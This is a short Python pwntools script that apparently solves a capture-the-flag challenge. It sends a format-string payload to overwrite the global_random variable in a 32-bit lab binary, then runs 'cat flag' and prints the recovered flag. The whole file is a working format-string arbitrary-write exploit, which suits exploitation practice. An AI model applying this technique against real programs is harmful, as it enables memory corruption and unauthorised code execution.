from pwn import *
import re

elf = ELF('fs-arbt-write-32')
io = elf.process()

# target address

addr = elf.symbols['global_random']

# target value for that address
target = 0xfaceb00c

# map address to target value
writes = {addr : target}

# generate format string with needed padding
payload = fmtstr_payload(7, writes, write_size="short")

io.sendline(payload)
sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
